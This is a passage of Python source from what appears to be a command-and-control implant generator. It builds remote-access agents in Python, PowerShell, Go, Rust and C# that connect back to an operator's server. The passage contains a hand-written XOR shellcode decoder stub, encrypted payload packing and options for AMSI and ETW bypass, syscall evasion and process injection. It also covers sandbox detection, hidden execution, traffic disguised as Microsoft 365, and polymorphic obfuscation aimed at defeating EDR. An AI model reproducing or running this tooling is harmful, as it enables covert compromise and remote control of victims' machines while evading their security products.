                    f'        Dim {junk_var} : {junk_var} = Int(Rnd * 500) + 1',
                ])
                lines.insert(pos, junk_type)
        vbs_code = '\n'.join(lines)

        # 8. Reassemble HTML + obfuscated VBS
        content = html_preamble + vbs_code + html_postamble

        # 9. Entropy reduce
        content = self.reduce_entropy_with_syntax(content, 'vbscript')

        return content

    def generate_bin_payload(self, agent_path: str, payload_type: int) -> str:
        """Generate XOR-encrypted .bin payload for external packer consumption

        Binary format:
            [4 bytes]  Magic: 0x53 0x50 0x42 0x4E ("SPBN")
            [1 byte]   Type: 0x01=ps1, 0x02=js, 0x03=hta, 0x04=py
            [16 bytes] XOR key (os.urandom)
            [4 bytes]  Original length (LE uint32)
            [N bytes]  XOR-encrypted payload

        Args:
            agent_path: Path to the generated agent file
            payload_type: Type byte (0x01-0x04)

        Returns:
            Path to the generated .bin file
        """
        with open(agent_path, 'rb') as f:
            payload = f.read()

        xor_key = os.urandom(16)
        encrypted = bytes(b ^ xor_key[i % 16] for i, b in enumerate(payload))

        bin_path = agent_path + '.bin'
        with open(bin_path, 'wb') as f:
            f.write(b'\x53\x50\x42\x4E')                    # Magic: SPBN
            f.write(struct.pack('B', payload_type))           # Type byte
            f.write(xor_key)                                  # 16-byte XOR key
            f.write(struct.pack('<I', len(payload)))          # Original length (LE)
            f.write(encrypted)                                # XOR-encrypted payload

        return bin_path

    def generate_raw_shellcode_blob(self, agent_path: str, payload_type: int, arch: str = 'x64') -> str:
        """Generate self-decoding shellcode blob with inline XOR decoder stub

        Blob layout:
            [stub bytes] XOR decoder (position-independent, jumps over key/len after decode)
            [16 bytes]   XOR key
            [4 bytes]    Payload length (LE)
            [N bytes]    XOR-encrypted payload

        The stub uses call/pop to get RIP/EIP-relative addressing, then XOR-decodes
        the payload in-place. After decoding, execution falls through to the raw payload.

        Args:
            agent_path: Path to the generated agent file
            payload_type: Type byte (unused in blob, kept for API consistency)
            arch: Target architecture ('x64' or 'x86')

        Returns:
            Path to the generated .sc.bin file
        """
        with open(agent_path, 'rb') as f:
            payload = f.read()

        xor_key = os.urandom(16)
        encrypted = bytes(b ^ xor_key[i % 16] for i, b in enumerate(payload))
        payload_len = len(payload)

        if arch == 'x64':
            # x64 decoder stub (~30 bytes):
            # call $+5 / pop rsi (get RIP) / lea rsi, [rsi + offset_to_key]
            # mov ecx, [rsi+16] (payload length) / lea rdi, [rsi+20] (payload start)
            # xor loop: xor byte [rdi+rcx-1], byte [rsi + (rcx-1)%16] / dec rcx / jnz loop
            stub = bytearray([
                0xE8, 0x00, 0x00, 0x00, 0x00,              # call $+5
                0x5E,                                        # pop rsi (rsi = addr of pop)
                0x48, 0x83, 0xC6, 0x1E,                     # add rsi, 30 (offset to key data)
                0x8B, 0x4E, 0x10,                            # mov ecx, [rsi+16] (payload len)
                0x48, 0x8D, 0x7E, 0x14,                     # lea rdi, [rsi+20] (payload start)
                # XOR decode loop:
                0x89, 0xC8,                                  # mov eax, ecx
                0xFF, 0xC8,                                  # dec eax
                0x83, 0xE0, 0x0F,                            # and eax, 0x0F (key index)
                0x8A, 0x14, 0x06,                            # mov dl, [rsi+rax] (key byte)
                0x30, 0x54, 0x0F, 0xFF,                      # xor [rdi+rcx-1], dl
                0xE2, 0xF2,                                  # loop (dec ecx, jnz -14)
                # Fall through to payload via jmp
                0xEB, 0x14,                                  # jmp +20 (skip key+len, land on payload)
            ])
        else:
            # x86 decoder stub (~25 bytes):
            stub = bytearray([
                0xE8, 0x00, 0x00, 0x00, 0x00,              # call $+5
                0x5E,                                        # pop esi (esi = addr of pop)
                0x83, 0xC6, 0x19,                            # add esi, 25 (offset to key data)
                0x8B, 0x4E, 0x10,                            # mov ecx, [esi+16] (payload len)
                0x8D, 0x7E, 0x14,                            # lea edi, [esi+20] (payload start)
                # XOR decode loop:
                0x89, 0xC8,                                  # mov eax, ecx
                0x48,                                        # dec eax
                0x83, 0xE0, 0x0F,                            # and eax, 0x0F
                0x8A, 0x14, 0x06,                            # mov dl, [esi+eax]
                0x30, 0x54, 0x0F, 0xFF,                      # xor [edi+ecx-1], dl
                0xE2, 0xF4,                                  # loop -12
                0xEB, 0x14,                                  # jmp +20 (skip key+len)
            ])

        blob = bytearray(stub)
        blob.extend(xor_key)                                  # 16-byte XOR key
        blob.extend(struct.pack('<I', payload_len))           # Payload length
        blob.extend(encrypted)                                # XOR-encrypted payload

        sc_path = agent_path + '.sc.bin'
        with open(sc_path, 'wb') as f:
            f.write(bytes(blob))

        return sc_path

    def generate_unique_encryption_key(self) -> str:
        """Generate unique encryption key for each agent"""
        random_bytes = os.urandom(16)
        return hashlib.sha256(random_bytes).hexdigest()[:24]

    def get_os_specific_code(self, target_os: str) -> dict:
        """Generate OS-specific code snippets for agent customization

        Args:
            target_os: 'windows', 'linux', 'macos', or 'auto'

        Returns:
            dict with 'init', 'commands', 'persistence' code snippets
        """
        os_code = {'init': '', 'commands': '', 'persistence': ''}

        if target_os == 'windows':
            init_func = self.random_var_name()
            os_code['init'] = f'''
def {init_func}():
    try:
        import ctypes
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        ctypes.windll.kernel32.SetErrorMode(0x0001 | 0x0002)
    except Exception:
        pass

{init_func}()
'''

            cmd_func = self.random_var_name()
            os_code['commands'] = f'''
def {cmd_func}(cmd):
    if cmd.startswith('powershell '):
        import subprocess
        return subprocess.run(['powershell', '-c', cmd[11:]], capture_output=True, text=True).stdout
    elif cmd == 'getuid':
        import getpass
        return getpass.getuser()
    return None
'''

        elif target_os == 'linux':
            init_func = self.random_var_name()
            os_code['init'] = f'''
def {init_func}():
    try:
        import os
        import sys
        if os.fork() > 0:
            sys.exit(0)
        os.setsid()
        if os.fork() > 0:
            sys.exit(0)
        sys.stdout.flush()
        sys.stderr.flush()
        with open('/dev/null', 'r') as f:
            os.dup2(f.fileno(), sys.stdin.fileno())
        with open('/dev/null', 'a+') as f:
            os.dup2(f.fileno(), sys.stdout.fileno())
        with open('/dev/null', 'a+') as f:
            os.dup2(f.fileno(), sys.stderr.fileno())
    except:
        pass
'''

            cmd_func = self.random_var_name()
            os_code['commands'] = f'''
def {cmd_func}(cmd):
    if cmd == 'getuid':
        import os
        return str(os.getuid())
    elif cmd == 'shell':
        import os
        return os.environ.get('SHELL', '/bin/sh')
    return None
'''

        elif target_os == 'macos':
            init_func = self.random_var_name()
            os_code['init'] = f'''
def {init_func}():
    try:
        import os
        import sys
        if os.fork() > 0:
            sys.exit(0)
        os.setsid()
    except:
        pass
'''

            cmd_func = self.random_var_name()
            os_code['commands'] = f'''
def {cmd_func}(cmd):
    if cmd.startswith('osascript '):
        import subprocess
        return subprocess.run(['osascript', '-e', cmd[10:]], capture_output=True, text=True).stdout
    elif cmd == 'getuid':
        import os
        return str(os.getuid())
    return None
'''

        return os_code

    def generate_python_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                              beacon_mode: bool = False, beacon_interval: int = 60, beacon_jitter: int = 0,
                              obfuscate: bool = True, unique_key: bool = True, target_os: str = 'auto',
                              amsi: bool = False, etw: bool = False, syscalls: str = None,
                              inject: str = None, inject_target: str = None, sleep_obf: str = None,
                              idle_encrypt: int = 30, profile: str = 'default',
                              redirector: str = None, bof: bool = False,
                              obfuscation: str = None,
                              transport: str = 'websocket', evasion: bool = True) -> str:
        """Generate Python agent with polymorphic obfuscation and OS-specific features

        Args:
            unique_key: Generate unique encryption key per agent (default True)
            target_os: Target OS ('windows', 'linux', 'macos', or 'auto' for current platform)
            amsi: Enable AMSI bypass (Windows only)
            etw: Enable ETW patching (Windows only)
            syscalls: Syscall mode ('direct', 'indirect', or None)
            inject: Process injection technique ('createthread', 'apc', 'hollowing', 'stomp', or None)
            inject_target: Target process for injection
            sleep_obf: Sleep obfuscation technique ('ekko', 'foliage', or None)
            idle_encrypt: Streaming mode idle threshold in seconds
            profile: Malleable C2 profile name
            transport: Transport protocol ('websocket', 'http', 'https')
        """
        # Determine target OS
        if target_os == 'auto':
            if sys.platform == 'win32':
                target_os = 'windows'
            elif sys.platform == 'darwin':
                target_os = 'macos'
            else:
                target_os = 'linux'

        print(f"[*] Generating agent for {target_os.upper()} via {transport.upper()}")

        # Resolve redirector — agents connect to redirector, not team server directly
        connect_host = c2_host
        connect_port = c2_port
        if redirector:
            from redirectors import load_redirector
            redir_config = load_redirector(redirector)
            if redir_config.domain:
                connect_host = redir_config.domain
            if redir_config.listen:
                listen_port = redir_config.listen.split(":")[-1]
                try:
                    connect_port = int(listen_port)
                except ValueError:
                    pass
            print(f"[*] Agent will connect via redirector: {connect_host}:{connect_port}")

        # Select template based on transport and mode
        if transport == 'dns':
            template_path = self.templates_dir / "agent_dns_template.py"
        elif transport == 'smb':
            template_path = self.templates_dir / "agent_smb_template.py"
        elif transport in ('http', 'https'):
            if beacon_mode:
                template_path = self.templates_dir / "agent_http_beacon_minimal.py"
            else:
                template_path = self.templates_dir / "agent_http_template.py"
        else:
            if beacon_mode:
                template_path = self.templates_dir / "agent_beacon_minimal.py"
            else:
                template_path = self.templates_dir / "agent_template.py"

        if not template_path.exists():
            raise FileNotFoundError(f"Template not found: {template_path}")

        with open(template_path, 'r') as f:
            content = f.read()

        from crypto.handshake import ServerIdentity, agent_wire_source
        wire_src = agent_wire_source(ServerIdentity.load().pub)
        hd_path = self.templates_dir / 'hidden_desktop.py'
        if hd_path.exists():
            wire_src += '\n' + hd_path.read_text()
        px_path = self.templates_dir / 'postex.py'
        if px_path.exists():
            wire_src += '\n' + px_path.read_text()
        shebang_at = content.find('\n', content.find('#!'))
        if shebang_at > 0:
            content = content[:shebang_at + 1] + '\n' + wire_src + '\n' + content[shebang_at + 1:]
        else:
            content = wire_src + '\n' + content

        # Generate unique key if requested
        if unique_key:
            encryption_key = self.generate_unique_encryption_key()
            if not hasattr(self, 'generated_keys'):
                self.generated_keys = []
            self.generated_keys.append(encryption_key)

        # Replace placeholders
        content = content.replace("{{C2_HOST}}", connect_host)
        content = content.replace("{{C2_PORT}}", str(connect_port))
        content = content.replace("{{ENCRYPTION_KEY}}", encryption_key)
        content = content.replace("{{BEACON_MODE}}", "True" if beacon_mode else "False")
        content = content.replace("{{BEACON_INTERVAL}}", str(beacon_interval))
        content = content.replace("{{BEACON_JITTER}}", str(beacon_jitter))

        # HTTP/HTTPS-specific placeholders
        if transport in ('http', 'https'):
            content = content.replace("{{C2_SCHEME}}", transport)
            content = content.replace("{{VERIFY_SSL}}", "False" if transport == 'https' else "True")

        # Add OS-specific code
        os_specific = self.get_os_specific_code(target_os)

        # Insert OS-specific initialization after imports
        import_end = content.find('\nSERVER_HOST')
        if import_end > 0:
            content = content[:import_end] + '\n' + os_specific['init'] + content[import_end:]

        # Build evasion config and inject evasion code
        evasion_cfg = EvasionConfig(
            amsi=amsi, etw=etw, syscalls=syscalls,
            inject=inject, inject_target=inject_target,
            sleep_obf=sleep_obf, idle_encrypt=idle_encrypt, profile=profile,
            bof=bof,
        )
        evasion_blocks = get_all_evasion_code('python', evasion_cfg)

        # Replace evasion placeholders (empty string for features not enabled)
        all_placeholders = [
            'EVASION_CRYPTO', 'EVASION_AMSI', 'EVASION_ETW',
            'EVASION_SYSCALLS', 'EVASION_INJECT', 'EVASION_SLEEP',
            'TRANSPORT_BLOCK',
        ]
        for ph in all_placeholders:
            content = content.replace('{{' + ph + '}}', evasion_blocks.get(ph, ''))

        # Print status for enabled features
        print(f"[*] AES-256-GCM encryption enabled")
        if amsi:
            print(f"[*] AMSI bypass enabled")
        if etw:
            print(f"[*] ETW patching enabled")
        if syscalls:
            gate_name = "Tartarus' Gate" if syscalls == 'indirect' else 'direct'
            print(f"[*] {'Indirect' if syscalls == 'indirect' else 'Direct'} syscalls enabled ({gate_name})")
        if inject:
            print(f"[*] Process injection enabled ({inject})")
        if sleep_obf:
            print(f"[*] Sleep obfuscation enabled ({sleep_obf})")
        if profile != 'default':
            print(f"[*] Malleable C2 profile: {profile}")

        # Inject platform-specific evasion module
        evasion_map = {
            'windows': (self._evasion_windows, 'AMSI bypass, ETW bypass, ntdll unhooking, sleep encryption, PPID spoof'),
            'linux': (self._evasion_linux, 'sandbox detect, ptrace evasion, process hiding, core dump disable'),
            'macos': (self._evasion_macos, 'sandbox detect, PT_DENY_ATTACH, process hiding, core dump disable'),
        }
        evasion_code, evasion_desc = evasion_map.get(target_os, ('', ''))
        if evasion_code and evasion:
            evasion_injection = self._prepare_python_evasion(evasion_code, target_os)
            shebang_end = content.find('\n', content.find('#!/usr/bin/env python3'))
            if shebang_end > 0:
                content = content[:shebang_end + 1] + evasion_injection + content[shebang_end + 1:]
            print(f"[*] Injected {target_os.upper()} evasion: {evasion_desc}")

        # Inject malleable C2 profile headers
        if self._malleable_profiles:
            content = self._inject_malleable_profile(content, transport)
            print(f"[*] Injected malleable C2 traffic profile")

        # Apply obfuscation
        if obfuscate:
            if obfuscation == 'dynamic':
                from obfuscators import registry
                content = registry.chain(content, 'python', evasion_cfg, names=['dynamic'])
                print(f"[*] Applied dynamic multi-layer obfuscation (unique fingerprint)")
            elif obfuscation and ',' in obfuscation:
                from obfuscators import registry
                names = [n.strip() for n in obfuscation.split(',')]
                content = registry.chain(content, 'python', evasion_cfg, names=names)
                print(f"[*] Applied custom obfuscation pipeline: {', '.join(names)}")
            elif obfuscation:
                from obfuscators import registry
                content = registry.chain(content, 'python', evasion_cfg, names=[obfuscation])
                print(f"[*] Applied obfuscation: {obfuscation}")
            else:
                content = self.obfuscate_strings(content)
                print(f"[*] Applied polymorphic obfuscation with EDR evasion")

            # Apply code morphing engine (makes each agent structurally unique)
            if self._morphing_engine:
                try:
                    content = self._morphing_engine.morph_python_source(content, intensity='high')
                    # Atomize critical strings (register, checkin, command, etc.)
                    protocol_strings = ['register', 'checkin', 'command', 'response', 'heartbeat',
                                        'agent_id', 'metadata', 'hostname', 'username', 'type',
                                        'beacon', 'streaming', 'output', 'kill']
                    for ps in protocol_strings:
                        atomized = self._morphing_engine.atomize_string(ps)
                        # Only replace string literals, not variable/function names
                        content = content.replace(f"'{ps}'", atomized)

                    print(f"[*] Applied code morphing: control flow flattening, opaque predicates, string atomization")
                except Exception as e:
                    print(f"[!] Morphing engine warning: {e}")

        # Save agent
        jitter_suffix = f"_jitter{beacon_jitter}" if beacon_mode and beacon_jitter > 0 else ""
        mode_suffix = f"_beacon{beacon_interval}s{jitter_suffix}" if beacon_mode else "_stream"
        transport_suffix = f"_{transport}" if transport != 'websocket' else ""
        agent_hash = hashlib.md5(content.encode()).hexdigest()[:6]
        os_suffix = f"_{target_os}"
        output_file = self.output_dir / f"agent_{agent_hash}{transport_suffix}{mode_suffix}{os_suffix}.py"
        with open(output_file, 'w') as f:
            f.write(content)

        # Make executable
        os.chmod(output_file, 0o755)

        # Generate Windows launcher for detached execution
        if target_os == 'windows':
            launcher_file = output_file.with_name(output_file.stem + '_launcher.py')
            agent_basename = output_file.name
            launcher_code = f'''import subprocess, sys, os
agent = os.path.join(os.path.dirname(os.path.abspath(__file__)), "{agent_basename}")
subprocess.Popen(
    [sys.executable, agent],
    creationflags=0x01000008,
    close_fds=True,
    stdin=subprocess.DEVNULL,
    stdout=subprocess.DEVNULL,
    stderr=subprocess.DEVNULL,
)
'''
            with open(launcher_file, 'w') as f:
                f.write(launcher_code)
            os.chmod(launcher_file, 0o755)
            print(f"[+] Windows launcher: {launcher_file}")

        print(f"[*] Agent customized for {target_os.upper()} with platform-specific features")
        return str(output_file)

    def generate_powershell_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                                   amsi: bool = False, etw: bool = False, syscalls: str = None,
                                   inject: str = None, inject_target: str = None, sleep_obf: str = None,
                                   idle_encrypt: int = 30, profile: str = 'default',
                                   redirector: str = None,
                                   transport: str = 'websocket', beacon_interval: int = 60,
                                   beacon_jitter: int = 0) -> str:
        """Generate PowerShell agent"""
        # Resolve redirector — agents connect to redirector, not team server directly
        connect_host = c2_host
        connect_port = c2_port
        if redirector:
            from redirectors import load_redirector
            redir_config = load_redirector(redirector)
            if redir_config.domain:
                connect_host = redir_config.domain
            if redir_config.listen:
                listen_port = redir_config.listen.split(":")[-1]
                try:
                    connect_port = int(listen_port)
                except ValueError:
                    pass
            print(f"[*] PowerShell agent will connect via redirector: {connect_host}:{connect_port}")

        if transport in ('http', 'https'):
            template_path = self.templates_dir / "agent_http_template.ps1"
        else:
            template_path = self.templates_dir / "agent_template.ps1"
        if not template_path.exists():
            raise FileNotFoundError(f"Template not found: {template_path}")
        content = template_path.read_text()
        hd_ps = self.templates_dir / 'hidden_desktop.ps1'
        if hd_ps.exists():
            content = hd_ps.read_text() + '\n' + content
        from crypto.handshake import ServerIdentity
        server_pub_hex = ServerIdentity.load().pub.hex()
        content = content.replace("{{C2_HOST}}", connect_host)
        content = content.replace("{{C2_PORT}}", str(connect_port))
        content = content.replace("{{ENCRYPTION_KEY}}", encryption_key)
        content = content.replace("{{SERVER_PUB}}", server_pub_hex)
        if transport in ('http', 'https'):
            content = content.replace("{{C2_SCHEME}}", transport)
            content = content.replace("{{VERIFY_SSL}}", "false" if transport == 'https' else "true")
            content = content.replace("{{BEACON_INTERVAL}}", str(beacon_interval))
            content = content.replace("{{BEACON_JITTER}}", str(beacon_jitter))
        output_file = self.output_dir / f"agent_{self.random_string(6)}_{transport}.ps1"
        output_file.write_text(content)
        return str(output_file)

    def generate_go_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                           transport: str = 'http', beacon_interval: int = 60, beacon_jitter: int = 0,
                           target_os: str = 'windows', target_arch: str = 'amd64',
                           garble: bool = True, unique_key: bool = True,
                           output_format: str = 'exe',
                           env_hostname: str = '', env_domain: str = '',
                           env_mac: str = '', env_registry: str = '',
                           env_string: str = '') -> str:
        """Generate compiled Go agent — native binary, no runtime dependencies.

        Args:
            output_format: 'exe' (default), 'dll' (Windows DLL), 'shellcode' (XOR-encrypted PE blob)

        Like Sliver/Havoc: cross-compiles a Go implant with garble obfuscation.
        Each build produces a unique binary with embedded config via ldflags.
        """
        import subprocess as _sp
        import shutil

        go_src = Path(__file__).parent / 'agent_go' / 'agent.go'
        if not go_src.exists():
            return f"Error: Go agent source not found at {go_src}"

        # Generate unique key
        if unique_key:
            encryption_key = self.generate_unique_encryption_key()
            if not hasattr(self, 'generated_keys'):
                self.generated_keys = []
            self.generated_keys.append(encryption_key)

        # Get malleable profile for URIs
        profile_name = 'microsoft365'
        uris = {'register': '/submit-form', 'checkin': '/api/v1/update', 'results': '/upload'}
        ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        if self._malleable_profiles:
            profile_names = self._malleable_profiles['get_profile_names']()
            profile_name = random.choice(profile_names)
            uris = self._malleable_profiles['generate_uris'](profile_name)
            headers = self._malleable_profiles['generate_http_headers'](profile_name)
            ua = headers.get('User-Agent', ua)
            profile = self._malleable_profiles['get_profile'](profile_name)
            print(f"[*] Traffic profile: {profile.get('name', profile_name)}")

        scheme = transport if transport in ('http', 'https') else 'http'

        # Build ldflags to embed config at compile time
        pkg = 'main'
        # Determine transport type and agent mode
        transport_type = transport if transport in ('websocket', 'ws') else scheme
        if transport in ('websocket', 'ws'):
            agent_mode = 'streaming'
        else:
            agent_mode = 'beacon' if beacon_interval > 0 else 'streaming'

        ldflag_parts = [
            f'-X {pkg}.configEndpoint={c2_host}',
            f'-X {pkg}.configPort={str(c2_port)}',
            f'-X {pkg}.configProtocol={scheme}',
            f'-X {pkg}.configTransport={transport_type}',
            f'-X {pkg}.configAuthToken={encryption_key}',
            f'-X {pkg}.pollInterval={str(beacon_interval)}',
            f'-X {pkg}.pollJitter={str(beacon_jitter)}',
            f'-X {pkg}.agentMode={agent_mode}',
            f'-X "{pkg}.syncPath={uris["register"]}"',
            f'-X "{pkg}.statusPath={uris["checkin"]}"',
            f'-X "{pkg}.telemetryPath={uris["results"]}"',
            f'-X "{pkg}.clientID={ua}"',
        ]
        from crypto.handshake import ServerIdentity
        ldflag_parts.append(f'-X {pkg}.configServerPub={ServerIdentity.load().pub.hex()}')

        # Environmental keying — lock agent to specific target environment
        if env_hostname:
            ldflag_parts.append(f'-X "{pkg}.configSysHostname={env_hostname}"')
        if env_domain:
            ldflag_parts.append(f'-X "{pkg}.configSysDomain={env_domain}"')
        if env_mac:
            ldflag_parts.append(f'-X "{pkg}.configSysMAC={env_mac}"')
        if env_registry:
            ldflag_parts.append(f'-X "{pkg}.configSysRegistry={env_registry}"')
        if env_string:
            ldflag_parts.append(f'-X "{pkg}.configSysString={env_string}"')

        ldflags = ' '.join(ldflag_parts)

        # Output filename
        ext = '.exe' if target_os == 'windows' else ''
        out_name = f"agent_{self.random_string(8)}_{target_os}_{target_arch}{ext}"
        out_path = self.output_dir / out_name

        # Output format
        if output_format == 'dll':
            ext = '.dll'
            print(f"[*] Output format: DLL (rundll32 compatible)")
        elif output_format == 'shellcode':
            ext = '.exe'  # Build EXE first, then convert
            print(f"[*] Output format: Shellcode (XOR-encrypted PE)")
        else:
            ext = '.exe' if target_os == 'windows' else ''

        # Build environment
        env = os.environ.copy()
        env['GOOS'] = target_os
        env['GOARCH'] = target_arch
        # DLL requires CGO for c-shared buildmode
        if output_format == 'dll':
            env['CGO_ENABLED'] = '1'
            mingw = shutil.which('x86_64-w64-mingw32-gcc')
            if mingw:
                env['CC'] = mingw
            else:
                print(f"[!] MinGW not found — DLL build requires x86_64-w64-mingw32-gcc")
                return "Error: MinGW required for DLL build"
        else:
            env['CGO_ENABLED'] = '0'

        # Use garble for obfuscation (like Sliver)
        garble_bin = shutil.which('garble') or os.path.expanduser('~/go/bin/garble')
        if garble and os.path.exists(garble_bin):
            build_cmd = [garble_bin, '-literals', '-tiny', '-seed=random', 'build']
            print(f"[*] Building with garble obfuscation (symbols stripped, literals encrypted)")
        else:
            build_cmd = ['go', 'build']
            if garble:
                print(f"[!] garble not found, using standard go build")

        # Add build tags for transport selection
        if transport in ('websocket', 'ws'):
            build_cmd.extend(['-tags', 'transport_ws'])
            print(f"[*] Transport: WebSocket (gorilla/websocket)")
        elif transport == 'dns':
            build_cmd.extend(['-tags', 'transport_dns'])
            print(f"[*] Transport: DNS")
        elif transport == 'smb':
            build_cmd.extend(['-tags', 'transport_smb'])
            print(f"[*] Transport: SMB")
        else:
            print(f"[*] Transport: HTTP/HTTPS (stdlib)")

        # DLL buildmode
        if output_format == 'dll':
            build_cmd.extend(['-buildmode=c-shared'])

        build_cmd.extend(['-ldflags', ldflags, '-trimpath', '-o', str(out_path.resolve())])

        print(f"[*] Cross-compiling Go agent: {target_os}/{target_arch}")

        result = _sp.run(
            build_cmd,
            cwd=str(go_src.parent),
            env=env,
            capture_output=True,
            text=True,
            timeout=600
        )

        if result.returncode != 0:
            if garble and garble_bin in str(build_cmd[0]):
                print(f"[!] Garble build failed, retrying with standard go build...")
                build_cmd[0:5] = ['go', 'build']
                result = _sp.run(
                    build_cmd, cwd=str(go_src.parent), env=env,
                    capture_output=True, text=True, timeout=600
                )
            if result.returncode != 0:
                print(f"[-] Build failed: {result.stderr[:200]}")
                return f"Error: {result.stderr[:200]}"

        file_size = out_path.stat().st_size
        file_hash = hashlib.sha256(open(out_path, 'rb').read()).hexdigest()[:12]
        fmt_label = {'exe': 'EXE', 'dll': 'DLL', 'shellcode': 'Shellcode'}
        print(f"[+] Go agent ({fmt_label.get(output_format, 'EXE')}): {out_name} ({file_size/1024:.0f} KB)")
        print(f"[+] SHA256: {file_hash}...")
        print(f"[+] Target: {target_os}/{target_arch} | Transport: {scheme.upper()}")

        # Post-process: convert to shellcode if requested
        if output_format == 'shellcode':
            from generators.shellcode import pe_to_shellcode
            sc_results = pe_to_shellcode(str(out_path), str(self.output_dir),
                                          name_prefix=f'shellcode_{self.random_string(6)}')
            print(f"[+] Shellcode generated in {len(sc_results)} formats:")
            for fmt, path in sc_results.items():
                print(f"    {fmt}: {path}")
            return sc_results.get('raw', str(out_path))

        return str(out_path)

    def generate_rust_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                             transport: str = 'http', beacon_interval: int = 60, beacon_jitter: int = 0,
                             target_os: str = 'windows', target_arch: str = 'amd64',
                             unique_key: bool = True, evasion: bool = True) -> str:
        """Generate compiled Rust agent."""
        import subprocess as _sp
        rust_src = Path(__file__).parent / 'agent_rust' / 'src' / 'main.rs'
        if not rust_src.exists():
            return f"Error: Rust agent source not found at {rust_src}"

        if unique_key:
            encryption_key = self.generate_unique_encryption_key()
            if not hasattr(self, 'generated_keys'):
                self.generated_keys = []
            self.generated_keys.append(encryption_key)

        # Get malleable profile
        uris = {'register': '/submit-form', 'checkin': '/api/v1/update', 'results': '/upload'}
        ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        if self._malleable_profiles:
            profile_names = self._malleable_profiles['get_profile_names']()
            profile_name = random.choice(profile_names)
            uris = self._malleable_profiles['generate_uris'](profile_name)
            headers = self._malleable_profiles['generate_http_headers'](profile_name)
            ua = headers.get('User-Agent', ua)
            profile = self._malleable_profiles['get_profile'](profile_name)
            print(f"[*] Traffic profile: {profile.get('name', profile_name)}")

        scheme = transport if transport in ('http', 'https') else 'http'

        # Replace placeholders in source
        with open(rust_src, 'r') as f:
            src = f.read()

        replacements = {
            '{{C2_HOST}}': c2_host, '{{C2_PORT}}': str(c2_port),
            '{{C2_SCHEME}}': scheme, '{{ENCRYPTION_KEY}}': encryption_key,
            '{{BEACON_INTERVAL}}': str(beacon_interval), '{{BEACON_JITTER}}': str(beacon_jitter),
            '{{REGISTER_URI}}': uris['register'], '{{CHECKIN_URI}}': uris['checkin'],
            '{{RESULT_URI}}': uris['results'], '{{USER_AGENT}}': ua,
            '{{SERVER_X25519_PUB}}': __import__('crypto.handshake', fromlist=['ServerIdentity']).ServerIdentity.load().pub.hex(),
            '{{EVASION_CALL}}': '#[cfg(windows)]\n    evasion::run();' if evasion else '// evasion disabled',
        }
        for k, v in replacements.items():
            src = src.replace(k, v)

        # Write temp source
        tmp_src = rust_src.parent / 'main.rs.tmp'
        with open(tmp_src, 'w') as f:
            f.write(src)

        # Backup and swap
        import shutil
        backup = rust_src.parent / 'main.rs.bak'
        shutil.copy(rust_src, backup)
        shutil.copy(tmp_src, rust_src)

        # Build
        rust_target = {'windows': 'x86_64-pc-windows-gnu', 'linux': 'x86_64-unknown-linux-gnu',
                       'darwin': 'aarch64-apple-darwin', 'macos': 'aarch64-apple-darwin'}
        target = rust_target.get(target_os, 'x86_64-pc-windows-gnu')

        cargo_bin = os.path.expanduser('~/.cargo/bin/cargo')
        if not os.path.exists(cargo_bin):
            cargo_bin = 'cargo'

        ext = '.exe' if target_os == 'windows' else ''
        out_name = f"agent_{self.random_string(8)}_{target_os}{ext}"

        build_cmd = [cargo_bin, 'build', '--release']
        if scheme == 'https':
            build_cmd.extend(['--features', 'tls'])
        if target_os != 'macos' and target_os != 'darwin':
            build_cmd.extend(['--target', target])

        print(f"[*] Cross-compiling Rust agent: {target_os}/{target_arch}")
        result = _sp.run(build_cmd, cwd=str(rust_src.parent.parent),
                          capture_output=True, text=True, timeout=120)

        # Restore original
        shutil.copy(backup, rust_src)
        os.remove(backup)
        os.remove(tmp_src)

        if result.returncode != 0:
            return f"Error: {result.stderr[:200]}"

        # Find output binary
        if target_os in ('macos', 'darwin'):
            built = rust_src.parent.parent / 'target' / 'release' / 'svcmonitor'
        else:
            built = rust_src.parent.parent / 'target' / target / 'release' / f'svcmonitor{ext}'

        if not built.exists():
            return f"Error: Built binary not found at {built}"

        out_path = self.output_dir / out_name
        shutil.copy(built, out_path)

        file_size = out_path.stat().st_size
        file_hash = hashlib.sha256(open(out_path, 'rb').read()).hexdigest()[:12]
        print(f"[+] Rust agent compiled: {out_name} ({file_size/1024:.0f} KB)")
        print(f"[+] SHA256: {file_hash}...")
        return str(out_path)

    def generate_csharp_agent(self, c2_host: str, c2_port: int, encryption_key: str = 'SOCKPUPPETS_KEY_2026',
                               transport: str = 'http', beacon_interval: int = 60, beacon_jitter: int = 0,
                               unique_key: bool = True) -> str:
        """Generate compiled C# .NET agent."""
        import subprocess as _sp
        cs_src = Path(__file__).parent / 'agent_csharp' / 'Program.cs'
        if not cs_src.exists():
            return f"Error: C# agent source not found at {cs_src}"

        if unique_key:
            encryption_key = self.generate_unique_encryption_key()
            if not hasattr(self, 'generated_keys'):
                self.generated_keys = []
            self.generated_keys.append(encryption_key)

        uris = {'register': '/submit-form', 'checkin': '/api/v1/update', 'results': '/upload'}
        ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        if self._malleable_profiles:
            profile_names = self._malleable_profiles['get_profile_names']()
            profile_name = random.choice(profile_names)
            uris = self._malleable_profiles['generate_uris'](profile_name)
            headers = self._malleable_profiles['generate_http_headers'](profile_name)
            ua = headers.get('User-Agent', ua)

        scheme = transport if transport in ('http', 'https') else 'http'

        import re, shutil
        from crypto.handshake import ServerIdentity
        server_pub_hex = ServerIdentity.load().pub.hex()

        def xor_encode(s, key=0x5A):
            return '{ ' + ', '.join(f'0x{b ^ key:02X}' for b in s.encode()) + ' }'

        byte_replacements = {
            '_ch': c2_host,
            '_cp': str(c2_port),
            '_cs': scheme,
            '_ek': encryption_key,
            '_ru': uris['register'],
            '_cu': uris['checkin'],
            '_ua': ua,
            '_sp': server_pub_hex,
        }

        int_replacements = {
            'BeaconSleep': str(beacon_interval),
            'BeaconJitter': str(beacon_jitter),
        }

        cs_files = list(cs_src.parent.glob('*.cs'))
        backups = {}
        for csf in cs_files:
            src_text = csf.read_text(errors='replace')
